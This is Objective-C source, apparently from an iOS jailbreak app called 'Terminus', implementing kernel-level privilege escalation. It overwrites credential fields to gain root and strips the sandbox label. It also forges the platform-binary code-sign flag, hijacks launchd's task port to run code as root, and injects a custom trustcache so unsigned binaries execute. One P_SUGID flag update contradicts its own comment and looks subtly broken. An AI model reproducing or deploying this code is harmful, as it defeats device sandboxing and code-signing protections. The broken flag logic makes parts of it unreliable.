        @"APP elevate audit proc_ro=0x%llx ucred=0x%llx label=0x%llx csflags=0x%x status=0x%x uid=%u/%u ok=%d",
        procRo, ucred, label, csflags, statusFlags, uid, getuid(), sane]);

    if (!sane) {
        TerminusProgress(@"APP elevate self-check failed");
        NSString *message = [NSString stringWithFormat:
            @"Terminus: kernel credential self-check failed, no write done (proc=0x%llx proc_ro=0x%llx ucred=0x%llx uid=%u/%u pid=%u/%d)",
            proc, procRo, ucred, uid, getuid(), procPid, getpid()];
        NSLog(@"[Terminus] %@", message);
        return [NSError errorWithDomain:JBErrorDomain code:JBErrorCodeFailedGetRoot userInfo:@{NSLocalizedDescriptionKey: message}];
    }

    // Read-only reference: launchd (pid 1) owns the root, unsandboxed,
    // platform credential that elevation would need to adopt.
    uint64_t launchdProc = proc_find(1);
    uint64_t launchdProcRo = 0, launchdUcred = 0, launchdLabel = 0;
    uint32_t launchdUid = 0, launchdCsflags = 0;
    BOOL launchdOK = launchdProc &&
        TerminusCheckedRead(launchdProc + koffsetof(proc, proc_ro), &launchdProcRo, sizeof(launchdProcRo)) && launchdProcRo &&
        TerminusCheckedRead(launchdProcRo + koffsetof(proc_ro, ucred), &launchdUcred, sizeof(launchdUcred)) && launchdUcred &&
        TerminusCheckedRead(launchdProcRo + koffsetof(proc_ro, csflags), &launchdCsflags, sizeof(launchdCsflags)) &&
        TerminusCheckedRead(launchdUcred + koffsetof(ucred, uid), &launchdUid, sizeof(launchdUid)) &&
        TerminusCheckedRead(launchdUcred + koffsetof(ucred, label), &launchdLabel, sizeof(launchdLabel));
    TerminusProgress([NSString stringWithFormat:
        @"APP elevate launchd ok=%d proc=0x%llx proc_ro=0x%llx ucred=0x%llx uid=%u csflags=0x%x label=0x%llx",
        launchdOK, launchdProc, launchdProcRo, launchdUcred, launchdUid, launchdCsflags, launchdLabel]);

    uint64_t diagSelfTask = proc_task(proc);
    uint64_t diagLaunchdTask = launchdProc ? proc_task(launchdProc) : 0;
    // The layout diagnostics are off by default. They issue many extra
    // bulk reads (which retarget the shared host_statistics64 cache record),
    // so only run them when TERMINUS_DIAG2 is set in the environment.
    if (NSProcessInfo.processInfo.environment[@"TERMINUS_DIAG2"] != nil) {
        TerminusRunReadOnlyDiagnosticsV2(diagSelfTask, diagLaunchdTask);
    }

    TerminusProgress(@"APP elevate rc begin");
    NSString *rcDetail = @"";
    BOOL rcOK = TerminusRunWritableRemoteCall(launchdProc, diagLaunchdTask, &rcDetail);
    NSTimeInterval elapsed = NSProcessInfo.processInfo.systemUptime - elevateStart;
    if (rcOK) {
        TerminusProgress([NSString stringWithFormat:@"APP elevate rc PASS (%@)", rcDetail]);
        NSString *message = [NSString stringWithFormat:
            @"Terminus: root reachable with writable-only kernel writes (launchd uid=0 shell). %@. No read-only zone was written. The app itself is still uid=%u status=0x%x. (%.2fs)",
            rcDetail, getuid(), statusFlags, elapsed];
        NSLog(@"[Terminus] %@", message);
        [[DOUIManager sharedInstance] sendLog:message debug:NO];
        return nil;
    }
    TerminusProgress([NSString stringWithFormat:@"APP elevate rc FAIL reason=ro-cred-zones detail=%@", rcDetail]);
    NSString *message = [NSString stringWithFormat:
        @"Terminus: cannot elevate. ucred, proc_ro (which holds the code-sign flags) and the sandbox label are in SPRR read-only zones on this kernel. Writable-only RemoteCall to launchd failed (%@). uid=%u status=0x%x (%.2fs)",
        rcDetail, getuid(), statusFlags, elapsed];
    NSLog(@"[Terminus] %@", message);
    [[DOUIManager sharedInstance] sendLog:message debug:NO];
    return [NSError errorWithDomain:JBErrorDomain code:JBErrorCodeFailedGetRoot userInfo:@{NSLocalizedDescriptionKey: message}];
}

- (NSString *)acquireTerminusLaunchdTaskPort
{
    TerminusProgress(@"APP taskbridge begin");
    uint64_t selfProc = proc_self();
    uint64_t launchdProc = proc_find(1);
    uint64_t selfTask = selfProc ? proc_task(selfProc) : 0;
    uint64_t launchdTask = launchdProc ? proc_task(launchdProc) : 0;
    TerminusPortBridgeInfo info = TerminusBridgeLaunchdTaskPort(selfTask, launchdTask);

    TerminusProgress([NSString stringWithFormat:
        @"APP taskbridge stage=%d self_task=0x%llx target_task=0x%llx slot=0x%x raw_hits=%d self_field=0x%llx self_raw=0x%llx self_bits=0x%x target_raw=0x%llx target_ptr=0x%llx target_word=0x%x target_kobject=0x%llx target_ok=%d write=%d donor_field=0x%llx donor_raw=0x%llx donor_bits=0x%x restore=%d send=0x%x recv=0x%x acquired=0x%x pid_kr=0x%x pid=%d basic_kr=0x%x lookup_kr=0x%x ports=%u slot2=0x%x",
        info.stage, selfTask, launchdTask, info.slotOffset, info.rawHits,
        info.selfField, info.selfRaw, info.selfBits, info.targetRaw, info.targetPtr,
        info.targetWord, info.targetKobject, info.targetOK, info.writeStatus,
        info.donorField, info.donorRaw, info.donorBits, info.restoreStatus,
        info.sendKR, info.recvKR, info.acquired, info.pidKR, info.pid, info.basicKR,
        info.lookupKR, info.lookupCount, info.slot2]);

    if (info.port != MACH_PORT_NULL) {
        gTerminusLaunchdTaskPort = info.port;
        TerminusProgress([NSString stringWithFormat:
            @"APP taskbridge PASS port=0x%x pid=%d ports=%u", info.port, info.pid, info.lookupCount]);
        NSString *line = [NSString stringWithFormat:
            @"Terminus: launchd task port acquired with writable-only kernel writes (port=0x%x, pid=%d, registered_ports=%u, slot2=0x%x)",
            info.port, info.pid, info.lookupCount, info.slot2];
        NSLog(@"[Terminus] %@", line);
        [[DOUIManager sharedInstance] sendLog:line debug:NO];
        return line;
    }

    TerminusProgress([NSString stringWithFormat:
        @"APP taskbridge FAIL stage=%d kr=0x%x send=0x%x recv=0x%x pid_kr=0x%x",
        info.stage, info.kr, info.sendKR, info.recvKR, info.pidKR]);
    NSString *line = [NSString stringWithFormat:
        @"Terminus: launchd task port bridge failed (stage=%d kr=0x%x send=0x%x recv=0x%x pid_kr=0x%x)",
        info.stage, info.kr, info.sendKR, info.recvKR, info.pidKR];
    NSLog(@"[Terminus] %@", line);
    [[DOUIManager sharedInstance] sendLog:line debug:NO];
    return line;
}

- (NSError *)elevatePrivileges
{
    if ([[DOEnvironmentManager sharedManager] isTerminusDirectMode]) {
        // iOS 27: uid, sandbox label and code-sign flags live in read-only zones.
        return [self elevatePrivilegesWritableOnly];
    }
    NSTimeInterval elevateStart = NSProcessInfo.processInfo.systemUptime;
    BOOL terminusDirect = [[DOEnvironmentManager sharedManager] isTerminusDirectMode];
    if (terminusDirect) TerminusProgress(@"APP elevate begin");
    uint64_t proc = proc_self();
    uint64_t ucred = proc_ucred(proc);
    if (terminusDirect) {
        TerminusProgress([NSString stringWithFormat:
            @"APP elevate proc=0x%llx ucred=0x%llx", proc, ucred]);
        // Refuse to write anything unless the self pointers and the reads
        // behind them are consistent with this process.
        uint32_t procPid = 0;
        uint32_t credUid = 0;
        uint64_t procRo = 0;
        BOOL sane = proc != 0 && ucred != 0 &&
            TerminusCheckedRead(proc + koffsetof(proc, pid), &procPid, sizeof(procPid)) &&
            procPid == (uint32_t)getpid() &&
            TerminusCheckedRead(ucred + koffsetof(ucred, uid), &credUid, sizeof(credUid)) &&
            credUid == (uint32_t)getuid() &&
            TerminusCheckedRead(proc + koffsetof(proc, proc_ro), &procRo, sizeof(procRo)) &&
            procRo != 0;
        NSString *line = [NSString stringWithFormat:
            @"Terminus: elevate proc=0x%llx ucred=0x%llx pid=%u/%d uid=%u/%d (%.2fs)",
            proc, ucred, procPid, getpid(), credUid, getuid(),
            NSProcessInfo.processInfo.systemUptime - elevateStart];
        NSLog(@"[Terminus] %@", line);
        [[DOUIManager sharedInstance] sendLog:line debug:NO];
        if (!sane) {
            TerminusProgress([NSString stringWithFormat:
                @"APP elevate self-check failed proc=0x%llx ucred=0x%llx pid=%u uid=%u",
                proc, ucred, procPid, credUid]);
            NSString *message = [NSString stringWithFormat:
                @"Terminus: kernel self-check failed, not elevating (proc=0x%llx ucred=0x%llx pid=%u uid=%u)",
                proc, ucred, procPid, credUid];
            return [NSError errorWithDomain:JBErrorDomain code:JBErrorCodeFailedGetRoot userInfo:@{NSLocalizedDescriptionKey: message}];
        }
    }
    
    // Keep the exact write order, but mark each write first so a stop inside
    // this batch shows which target the kernel refused.
    uint64_t idTargets[8] = {
        proc + koffsetof(proc, svuid),
        ucred + koffsetof(ucred, svuid),
        ucred + koffsetof(ucred, ruid),
        ucred + koffsetof(ucred, uid),
        proc + koffsetof(proc, svgid),
        ucred + koffsetof(ucred, rgid),
        ucred + koffsetof(ucred, svgid),
        ucred + koffsetof(ucred, groups),
    };
    int wr[8] = {0};
    if (terminusDirect) TerminusProgress(@"APP elevate write ids begin");
    for (int i = 0; i < 8; i++) {
        if (terminusDirect) TerminusProgress([NSString stringWithFormat:
            @"APP elevate write[%d] begin target=0x%llx", i, idTargets[i]]);
        wr[i] = kwrite32(idTargets[i], 0);
        if (terminusDirect) TerminusProgress([NSString stringWithFormat:
            @"APP elevate write[%d] done status=%d", i, wr[i]]);
    }
    
    // Add P_SUGID
    if (terminusDirect) TerminusProgress(@"APP elevate flag begin");
    uint32_t flag = kread32(proc + koffsetof(proc, flag));
    if ((flag & P_SUGID) != 0) {
        flag &= P_SUGID;
        kwrite32(proc + koffsetof(proc, flag), flag);
    }
    if (terminusDirect) TerminusProgress([NSString stringWithFormat:
        @"APP elevate flag done value=0x%x", flag]);
    
    if (terminusDirect) {
        TerminusProgress(@"APP elevate write ids done");
        for (int i = 0; i < 8; i++) {
            if (wr[i] != 0) {
                TerminusProgress([NSString stringWithFormat:
                    @"APP elevate write[%d] failed (%d)", i, wr[i]]);
                NSString *message = [NSString stringWithFormat:
                    @"Terminus: elevate write[%d] failed (%d): %s",
                    i, wr[i], terminus_last_error()];
                NSLog(@"[Terminus] %@", message);
                return [NSError errorWithDomain:JBErrorDomain code:JBErrorCodeFailedGetRoot userInfo:@{NSLocalizedDescriptionKey: message}];
            }
        }
        uint32_t memUid = 0;
        uint32_t memGid = 0;
        BOOL readUid = TerminusCheckedRead(ucred + koffsetof(ucred, uid), &memUid, sizeof(memUid));
        BOOL readGid = TerminusCheckedRead(ucred + koffsetof(ucred, rgid), &memGid, sizeof(memGid));
        NSString *line = [NSString stringWithFormat:
            @"Terminus: elevate ids uid=%d gid=%d mem_uid=%d mem_gid=%d (%.2fs)",
            getuid(), getgid(), readUid ? (int)memUid : -1, readGid ? (int)memGid : -1,
            NSProcessInfo.processInfo.systemUptime - elevateStart];
        NSLog(@"[Terminus] %@", line);
        [[DOUIManager sharedInstance] sendLog:line debug:NO];
        TerminusProgress([NSString stringWithFormat:
            @"APP elevate ids uid=%d gid=%d mem_uid=%d mem_gid=%d",
            getuid(), getgid(), readUid ? (int)memUid : -1, readGid ? (int)memGid : -1]);
    }
    if (getuid() != 0) return [NSError errorWithDomain:JBErrorDomain code:JBErrorCodeFailedGetRoot userInfo:@{NSLocalizedDescriptionKey:[NSString stringWithFormat:@"Failed to get root, uid still %d", getuid()]}];
    if (getgid() != 0) return [NSError errorWithDomain:JBErrorDomain code:JBErrorCodeFailedGetRoot userInfo:@{NSLocalizedDescriptionKey:[NSString stringWithFormat:@"Failed to get root, gid still %d", getgid()]}];
    
    // Unsandbox
    if (terminusDirect) TerminusProgress(@"APP elevate unsandbox begin");
    uint64_t label = kread_ptr(ucred + koffsetof(ucred, label));
    if (terminusDirect) {
        TerminusProgress([NSString stringWithFormat:
            @"APP elevate unsandbox label=0x%llx", label]);
        NSString *line = [NSString stringWithFormat:@"Terminus: elevate unsandboxing label=0x%llx (%.2fs)",
            label, NSProcessInfo.processInfo.systemUptime - elevateStart];
        NSLog(@"[Terminus] %@", line);
        [[DOUIManager sharedInstance] sendLog:line debug:NO];
        if (!label) {
            return [NSError errorWithDomain:JBErrorDomain code:JBErrorCodeFailedUnsandbox userInfo:@{NSLocalizedDescriptionKey: @"Terminus: failed to read sandbox label"}];
        }
    }
    mac_label_set(label, 1, -1);
    NSError *error = nil;
    [[NSFileManager defaultManager] contentsOfDirectoryAtPath:@"/var" error:&error];
    if (error) return [NSError errorWithDomain:JBErrorDomain code:JBErrorCodeFailedUnsandbox userInfo:@{NSLocalizedDescriptionKey:[NSString stringWithFormat:@"Failed to unsandbox, /var does not seem accessible (%s)", error.description.UTF8String]}];
    if (terminusDirect) {
        TerminusProgress(@"APP elevate unsandbox done");
        NSString *line = [NSString stringWithFormat:@"Terminus: elevate unsandboxed (%.2fs)", NSProcessInfo.processInfo.systemUptime - elevateStart];
        NSLog(@"[Terminus] %@", line);
        [[DOUIManager sharedInstance] sendLog:line debug:NO];
    }
    setenv("HOME", "/var/root", true);
    setenv("CFFIXED_USER_HOME", "/var/root", true);
    setenv("TMPDIR", "/var/tmp", true);
    
    // FUCKING dirhelper caches the temporary path
    // So we have to do userland patchfinding to find the fucking string and overwrite it
    /*char **pain = NULL;
    uint32_t *dirhelperData = (uint32_t *)_dirhelper;
    for (int i = 0; i < 100; i++) {
        arm64_register destinationReg;
        uint64_t imm = 0;
        if (arm64_dec_ldr_imm(dirhelperData[i], &destinationReg, NULL, &imm, NULL, NULL) == 0) {
            if (ARM64_REG_GET_NUM(destinationReg) == 1) {
                uint32_t *adrpAddr = &dirhelperData[i - 1];
                uint64_t adrpTarget = 0;
                uint32_t adrpInst = *adrpAddr;
                if (arm64_dec_adr_p(adrpInst, (uint64_t)adrpAddr, &adrpTarget, NULL, NULL) == 0) {
                    pain = (char **)(uint64_t)(adrpTarget + imm);
                    break;
                }
            }
        }
    }
    *pain = strdup("/var/tmp");*/
    
    // Get CS_PLATFORM_BINARY
    if (terminusDirect) {
        TerminusProgress(@"APP elevate platformize begin");
        [[DOUIManager sharedInstance] sendLog:[NSString stringWithFormat:@"Terminus: elevate platformizing (%.2fs)", NSProcessInfo.processInfo.systemUptime - elevateStart] debug:NO];
    }
    proc_csflags_set(proc, CS_PLATFORM_BINARY);
    uint32_t csflags;
    csops(getpid(), CS_OPS_STATUS, &csflags, sizeof(csflags));
    if (!(csflags & CS_PLATFORM_BINARY)) return [NSError errorWithDomain:JBErrorDomain code:JBErrorCodeFailedPlatformize userInfo:@{NSLocalizedDescriptionKey:@"Failed to get CS_PLATFORM_BINARY"}];
    if (terminusDirect) {
        TerminusProgress(@"APP elevate platformize done");
        NSString *line = [NSString stringWithFormat:@"Terminus: elevate platformized (%.2fs)", NSProcessInfo.processInfo.systemUptime - elevateStart];
        NSLog(@"[Terminus] %@", line);
        [[DOUIManager sharedInstance] sendLog:line debug:NO];
        TerminusProgress(@"APP elevate done");
    }
    
    return nil;
}

- (NSError *)showNonDefaultSystemApps
{
    _CFPreferencesSetValueWithContainer(CFSTR("SBShowNonDefaultSystemApps"), kCFBooleanTrue, CFSTR("com.apple.springboard"), CFSTR("mobile"), kCFPreferencesAnyHost, kCFPreferencesNoContainer);
    _CFPreferencesSynchronizeWithContainer(CFSTR("com.apple.springboard"), CFSTR("mobile"), kCFPreferencesAnyHost, kCFPreferencesNoContainer);
    return nil;
}

- (NSError *)ensureDevModeEnabled
{
    BOOL terminusDirect = [[DOEnvironmentManager sharedManager] isTerminusDirectMode];
    if (@available(iOS 16.0, *)) {
        if (terminusDirect) TerminusProgress(@"APP devmode read begin");
        uint64_t developer_mode_storage = 0;
        if (ksymbol(developer_mode_enabled)) {
            developer_mode_storage = kread64(ksymbol(developer_mode_enabled));
        }
        else if (ksymbol_txm(txm_developer_mode_storage)) {
            developer_mode_storage = ksymbol_txm(txm_developer_mode_storage);
        }

        if (terminusDirect) {
            TerminusProgress([NSString stringWithFormat:
                @"APP devmode storage=0x%llx ksymbol=0x%llx txm=0x%llx",
                developer_mode_storage, ksymbol(developer_mode_enabled),
                ksymbol_txm(txm_developer_mode_storage)]);
            NSString *line = [NSString stringWithFormat:
                @"Terminus: devmode storage=0x%llx ksymbol=0x%llx txm=0x%llx txmSlide=0x%llx sptmSlide=0x%llx",
                developer_mode_storage, ksymbol(developer_mode_enabled),
                ksymbol_txm(txm_developer_mode_storage),
                gSystemInfo.kernelConstant.txmSlide,
                gSystemInfo.kernelConstant.sptmSlide];
            NSLog(@"[Terminus] %@", line);
            [[DOUIManager sharedInstance] sendLog:line debug:NO];
        }
        if (developer_mode_storage && terminusDirect) {
            TerminusProgress([NSString stringWithFormat:
                @"APP devmode write skipped (writable-only) storage=0x%llx", developer_mode_storage]);
        }
        if (developer_mode_storage && !terminusDirect) {
            int devModeWrite = kwrite8(developer_mode_storage, 1);
            if (terminusDirect) {
                TerminusProgress([NSString stringWithFormat:@"APP devmode write=%d", devModeWrite]);
                NSString *line = [NSString stringWithFormat:@"Terminus: devmode write=%d", devModeWrite];
                NSLog(@"[Terminus] %@", line);
                [[DOUIManager sharedInstance] sendLog:line debug:NO];
            }
        }
    }
    return nil;
}

- (NSError *)loadBasebinTrustcache
{
    if ([[DOEnvironmentManager sharedManager] isTerminusDirectMode]) {
        // Already uploaded from the staged basebin.tar copy before the root
        // helper was spawned (the helper itself is a BaseBin binary).
        TerminusProgress(@"APP basebin trustcache already uploaded");
        return nil;
    }
    trustcache_file_v1 *basebinTcFile = NULL;
    if (trustcache_file_build_from_path(JBROOT_PATH("/basebin/basebin.tc"), &basebinTcFile) == 0) {
        int r = trustcache_file_upload_with_uuid(basebinTcFile, BASEBIN_TRUSTCACHE_UUID);
        free(basebinTcFile);
        if (r != 0) return [NSError errorWithDomain:JBErrorDomain code:JBErrorCodeFailedBasebinTrustcache userInfo:@{NSLocalizedDescriptionKey : [NSString stringWithFormat:@"Failed to upload BaseBin trustcache: %d", r]}];
        return nil;
    }
    return [NSError errorWithDomain:JBErrorDomain code:JBErrorCodeFailedBasebinTrustcache userInfo:@{NSLocalizedDescriptionKey : @"Failed to load BaseBin trustcache"}];
}

struct boomerang_info {
    mach_port_t serverPort;
    dispatch_semaphore_t boomerangDone;
};

void *boomerang_server(struct boomerang_info *info)
{
    while (true) {
        xpc_object_t xdict = nil;
        if (!xpc_pipe_receive(info->serverPort, &xdict)) {
            if (jbserver_received_boomerang_xpc_message(&gBoomerangServer, xdict) == JBS_BOOMERANG_DONE) {
                dispatch_semaphore_signal(info->boomerangDone);
                break;
            }
        }
    }
    return NULL;
}

- (NSError *)installTerminusTemplatesForLaunchd
{
    if (![[DOEnvironmentManager sharedManager] isTerminusDirectMode]) return nil;

    NSString *frameworkPath = [[NSBundle mainBundle].bundlePath stringByAppendingPathComponent:@"Frameworks/Terminus.framework"];
    NSBundle *terminusBundle = [NSBundle bundleWithPath:frameworkPath];
    if (!terminusBundle) {
        return [NSError errorWithDomain:JBErrorDomain code:JBErrorCodeFailedLaunchdInjection userInfo:@{NSLocalizedDescriptionKey : @"Failed to find Terminus resources"}];
    }

    NSString *destinationPath = JBROOT_PATH(@"/basebin/terminus");
    NSError *error = nil;
    [[NSFileManager defaultManager] createDirectoryAtPath:destinationPath withIntermediateDirectories:YES attributes:nil error:&error];
    if (error) return error;

    for (NSURL *resourceURL in [terminusBundle URLsForResourcesWithExtension:@"hwx" subdirectory:nil]) {
        NSString *destinationFile = [destinationPath stringByAppendingPathComponent:resourceURL.lastPathComponent];
        [[NSFileManager defaultManager] removeItemAtPath:destinationFile error:nil];
        if (![[NSFileManager defaultManager] copyItemAtURL:resourceURL toURL:[NSURL fileURLWithPath:destinationFile] error:&error]) {
            return error;
        }
    }

    // Publish this app's Terminus report file so launchd's own KRWContext appends
    // its startup marks to the same file that Settings -> Terminus Framework Log
    // reads.
    NSArray<NSString *> *documentPaths = NSSearchPathForDirectoriesInDomains(NSDocumentDirectory, NSUserDomainMask, YES);
    NSString *reportPath = documentPaths.count ? [documentPaths.firstObject stringByAppendingPathComponent:@"krw-probe.txt"] : nil;
    if (!reportPath.length) {
        return [NSError errorWithDomain:JBErrorDomain code:JBErrorCodeFailedLaunchdInjection userInfo:@{NSLocalizedDescriptionKey : @"Failed to resolve Terminus report path"}];
    }
    NSString *markerPath = [destinationPath stringByAppendingPathComponent:@"report-path"];
    if (![[reportPath dataUsingEncoding:NSUTF8StringEncoding] writeToFile:markerPath atomically:YES]) {
        return [NSError errorWithDomain:JBErrorDomain code:JBErrorCodeFailedLaunchdInjection userInfo:@{NSLocalizedDescriptionKey : [NSString stringWithFormat:@"Failed to write Terminus report path marker at %@", markerPath]}];
    }
    return nil;
}

- (NSError *)terminusEnvironmentError:(NSString *)message
{
    return [NSError errorWithDomain:JBErrorDomain code:JBErrorCodeFailedGetRoot userInfo:@{NSLocalizedDescriptionKey : message ?: @"Terminus environment error"}];
}

- (NSString *)terminusFileTail:(NSString *)path maxLength:(NSUInteger)maxLength
{
    NSString *text = [NSString stringWithContentsOfFile:path encoding:NSUTF8StringEncoding error:nil];
    if (!text.length) return @"";
    if (text.length > maxLength) text = [text substringFromIndex:text.length - maxLength];
    return [text stringByTrimmingCharactersInSet:[NSCharacterSet whitespaceAndNewlineCharacterSet]];
}

// Terminus direct mode: the app cannot become root, so it extracts the bundled
// BaseBin archive into its container, uploads the BaseBin trustcache from that
// copy, and asks launchd (pid 1, uid 0) to spawn the terminushelper binary as a
// root process. The helper creates the jailbreak root, /var/jb, BaseBin and the
// Procursus bootstrap and writes a result file into Documents.
- (NSError *)prepareTerminusEnvironment
{
    TerminusProgress(@"APP rootenv begin");
    NSFileManager *fileManager = [NSFileManager defaultManager];
    NSString *docs = NSSearchPathForDirectoriesInDomains(NSDocumentDirectory, NSUserDomainMask, YES).firstObject;
    NSString *bundlePath = [NSBundle mainBundle].bundlePath;
    if (!docs.length || !bundlePath.length) {
        return [self terminusEnvironmentError:@"Terminus: cannot resolve app paths"];
    }
    NSString *stagePath = [docs stringByAppendingPathComponent:@"terminus-stage"];
    NSString *resultPath = [docs stringByAppendingPathComponent:@"terminus-helper.result"];
    NSString *configPath = [docs stringByAppendingPathComponent:@"terminus-helper.conf"];
    NSString *logPath = [docs stringByAppendingPathComponent:@"terminus-helper.log"];
    NSString *bootstrapTarPath = [docs stringByAppendingPathComponent:@"terminus-bootstrap.tar"];
    NSString *bundleBasebinTar = [bundlePath stringByAppendingPathComponent:@"basebin.tar"];

    // 1. Extract the bundled BaseBin archive into the app container so the root
    //    helper can be started from there.
    [fileManager removeItemAtPath:stagePath error:nil];
    int extractRC = libarchive_unarchive(bundleBasebinTar.fileSystemRepresentation, stagePath.fileSystemRepresentation);
    TerminusProgress([NSString stringWithFormat:@"APP rootenv extract basebin rc=%d", extractRC]);
    if (extractRC != 0) {
        return [self terminusEnvironmentError:[NSString stringWithFormat:@"Terminus: extracting basebin.tar failed (%d)", extractRC]];
    }
    NSString *helperPath = [stagePath stringByAppendingPathComponent:@"basebin/terminushelper"];
    NSString *tcPath = [stagePath stringByAppendingPathComponent:@"basebin/basebin.tc"];
    if (![fileManager fileExistsAtPath:helperPath] || ![fileManager fileExistsAtPath:tcPath]) {
        return [self terminusEnvironmentError:@"Terminus: basebin.tar has no terminushelper or basebin.tc"];
    }
    chmod(helperPath.fileSystemRepresentation, 0755);

    // 2. Upload the BaseBin trustcache from the extracted copy. The helper is a
    //    BaseBin binary, so it only executes after this succeeds.
    uint64_t tcRootSymbol = ksymbol_txm(txm_trustcache_root);
    // iOS 18.1+ removed the trustcache size field and iOS 18.4+ removed the prev
    // pointer. On iOS 27 the TXM trustcache list node is 0x20 bytes:
    // +0x00 next, +0x08 type (u8) / flags (u8), +0x10 size, +0x18 data pointer.
    // Only the root, the file pointer offset and the struct size must be sane.
    BOOL tcLayoutOK = tcRootSymbol != 0 && ksizeof(trustcache) >= sizeof(uint64_t) &&
        koffsetof(trustcache, fileptr) != 0 &&
        koffsetof(trustcache, fileptr) <= ksizeof(trustcache) - sizeof(uint64_t) &&
        koffsetof(trustcache, nextptr) <= ksizeof(trustcache) - sizeof(uint64_t);
    TerminusProgress([NSString stringWithFormat:
        @"APP rootenv tc layout root=0x%llx sptmargs=0x%llx next=0x%llx prev=0x%llx file=0x%llx size=0x%llx type=0x%llx struct=0x%llx ok=%d",
        tcRootSymbol, ksymbol(SPTMArgs), koffsetof(trustcache, nextptr), koffsetof(trustcache, prevptr),
        koffsetof(trustcache, fileptr), koffsetof(trustcache, size), koffsetof(trustcache, type),
        ksizeof(trustcache), tcLayoutOK]);
    if (!tcLayoutOK) {
        return [self terminusEnvironmentError:[NSString stringWithFormat:@"Terminus: trustcache layout is incomplete (root=0x%llx next=0x%llx file=0x%llx size=0x%llx struct=0x%llx)", tcRootSymbol, koffsetof(trustcache, nextptr), koffsetof(trustcache, fileptr), koffsetof(trustcache, size), ksizeof(trustcache)]];
    }

    // Probe the TXM trustcache lists the same way libjailbreak walks them:
    // *(txm_trustcache_root + 0x20) is the list object and its first word is the
    // head of the list used for dynamically loaded trustcaches. Dump the raw
    // node words of the first few entries so the iOS 27 layout is visible in the
    // log, and only upload when at least one node matches the expected layout.
    uint64_t tcL0Head = 0, tcL1Head = 0, tcListObject = 0, tcL2Head = 0, tcL3Head = 0;
    TerminusCheckedRead(tcRootSymbol + 0x10, &tcL0Head, sizeof(tcL0Head));
    TerminusCheckedRead(tcRootSymbol + 0x18, &tcL1Head, sizeof(tcL1Head));
    BOOL tcListProbeOK = TerminusCheckedRead(tcRootSymbol + 0x20, &tcListObject, sizeof(tcListObject)) && tcListObject != 0;
    if (tcListProbeOK) {
        TerminusCheckedRead(tcListObject, &tcL2Head, sizeof(tcL2Head));
        TerminusCheckedRead(tcListObject + 8, &tcL3Head, sizeof(tcL3Head));
    }
    TerminusProgress([NSString stringWithFormat:
        @"APP rootenv tc lists ok=%d root=0x%llx l0=0x%llx l1=0x%llx obj=0x%llx l2=0x%llx l3=0x%llx",
        tcListProbeOK, tcRootSymbol, tcL0Head, tcL1Head, tcListObject, tcL2Head, tcL3Head]);
    // TXM's list walker reads the version word at the data pointer exactly as
    // stored (the low bits are part of the address, and kernel reads accept the
    // MTE tag nibble), and bug-checks when size is zero with a non-zero pointer.
    // So read both the raw pointer and its 8-aligned form and accept the node
    // when either one yields a valid trustcache version.
    BOOL tcLayoutMatches = NO;
    int tcNodeCount = 0;
    uint64_t tcTail = 0, tcTailNext = 0;
    uint64_t tcCursor = tcL2Head;
    for (int tcStep = 0; tcStep < 64 && tcCursor != 0; tcStep++) {
        if ((tcCursor & 7) != 0 || ((tcCursor | 0x0f00000000000000ULL) & 0xffff800000000000ULL) != 0xffff800000000000ULL) break;
        uint64_t words[4] = {0};
        if (!TerminusCheckedRead(tcCursor, words, sizeof(words))) break;
        tcNodeCount++;
        tcTail = tcCursor;
        tcTailNext = words[0];
        if (tcStep < 4) {
            uint64_t type = words[1] & 0xff;
            uint64_t flags = (words[1] >> 8) & 0xff;
            uint64_t size = words[2];
            uint64_t ptr = words[3];
            uint32_t verRaw = 0xffffffff, verAligned = 0xffffffff;
            BOOL ptrInRange = ptr != 0 &&
                ((ptr | 0x0f00000000000000ULL) & 0xffff800000000000ULL) == 0xffff800000000000ULL;
            BOOL rawReadable = ptrInRange && TerminusCheckedRead(ptr, &verRaw, sizeof(verRaw));
            BOOL alignedReadable = ptrInRange && TerminusCheckedRead(ptr & ~7ULL, &verAligned, sizeof(verAligned));
            uint64_t extra[4] = {0};
            BOOL extraReadable = TerminusCheckedRead(tcCursor + 0x20, extra, sizeof(extra));
            uint32_t tcCount = 0xffffffff;
            BOOL countReadable = ptrInRange && TerminusCheckedRead(ptr + 0x14, &tcCount, sizeof(tcCount));
            TerminusProgress([NSString stringWithFormat:
                @"APP rootenv tc node%d addr=0x%llx next=0x%llx hdr=0x%llx type=0x%llx flags=0x%llx size=0x%llx ptr=0x%llx raw=%d ver=0x%x align=%d vera=0x%x extra=%d ex0=0x%llx ex1=0x%llx ex2=0x%llx ex3=0x%llx cnt=%d count=0x%x",
                tcStep, tcCursor, words[0], words[1], type, flags, size, ptr, rawReadable, verRaw, alignedReadable, verAligned, extraReadable, extra[0], extra[1], extra[2], extra[3], countReadable, tcCount]);
            if (type >= 4 && type <= 0x1b && size != 0 &&
                ((rawReadable && verRaw <= 3) || (alignedReadable && verAligned <= 3))) {
                tcLayoutMatches = YES;
            }
        }
        tcCursor = words[0];
    }
    TerminusProgress([NSString stringWithFormat:@"APP rootenv tc tail count=%d tail=0x%llx tailnext=0x%llx", tcNodeCount, tcTail, tcTailNext]);
    TerminusProgress([NSString stringWithFormat:@"APP rootenv tc layout matches=%d", tcLayoutMatches]);
    if (!tcLayoutMatches) {
        return [self terminusEnvironmentError:@"Terminus: the TXM trustcache list does not match the expected iOS 27 node layout"];
    }
    trustcache_file_v1 *basebinTcFile = NULL;
    TerminusProgress(@"APP rootenv tc build begin");
    int buildResult = trustcache_file_build_from_path(tcPath.fileSystemRepresentation, &basebinTcFile);
    TerminusProgress([NSString stringWithFormat:@"APP rootenv tc build rc=%d", buildResult]);
    if (buildResult != 0) {
        return [self terminusEnvironmentError:@"Terminus: building the BaseBin trustcache from the staged copy failed"];
    }
    int sessionStatus = [self acquireAppBulkSession];
    if (sessionStatus != 0) {
        free(basebinTcFile);
        return [self terminusEnvironmentError:[NSString stringWithFormat:@"Terminus: fast session unavailable for the BaseBin trustcache (%d)", sessionStatus]];
    }
    int uploadResult = trustcache_file_upload_with_uuid(basebinTcFile, BASEBIN_TRUSTCACHE_UUID);
    free(basebinTcFile);
    TerminusProgress([NSString stringWithFormat:@"APP rootenv trustcache upload=%d", uploadResult]);
    if (uploadResult != 0) {
        return [self terminusEnvironmentError:[NSString stringWithFormat:@"Terminus: uploading the BaseBin trustcache failed (%d)", uploadResult]];
    }

    // 3. The helper has no zstd decoder, so hand it a plain tar.
    NSError *decompressError = [[DOEnvironmentManager sharedManager] decompressBootstrapToTarPath:bootstrapTarPath];
    TerminusProgress([NSString stringWithFormat:@"APP rootenv bootstrap tar ok=%d", decompressError == nil]);
    if (decompressError) {
        return decompressError;
    }

